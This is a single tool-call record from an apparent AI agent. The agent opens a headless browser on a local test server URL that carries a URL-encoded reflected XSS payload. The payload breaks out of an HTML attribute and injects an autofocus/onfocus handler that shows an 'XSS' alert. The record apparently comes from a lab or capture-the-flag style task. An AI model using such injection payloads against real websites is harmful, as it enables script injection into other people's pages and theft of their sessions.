# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: headless模式打开payload URL避免X server问题

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, success when page loads in headless mode without X server error; if alert dialog intercepts, need to handle it","directly_call_identifier":"headless_open_xss_payload","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"verify-poison","timeout":15,"url":"http://127.0.0.1:32795/page?name=%22%20autofocus%20onfocus%3Dalert%28String.fromCharCode%2888%2C83%2C83%29%29"},"human_readable_thought":"headless模式打开payload URL避免X server问题"}
```

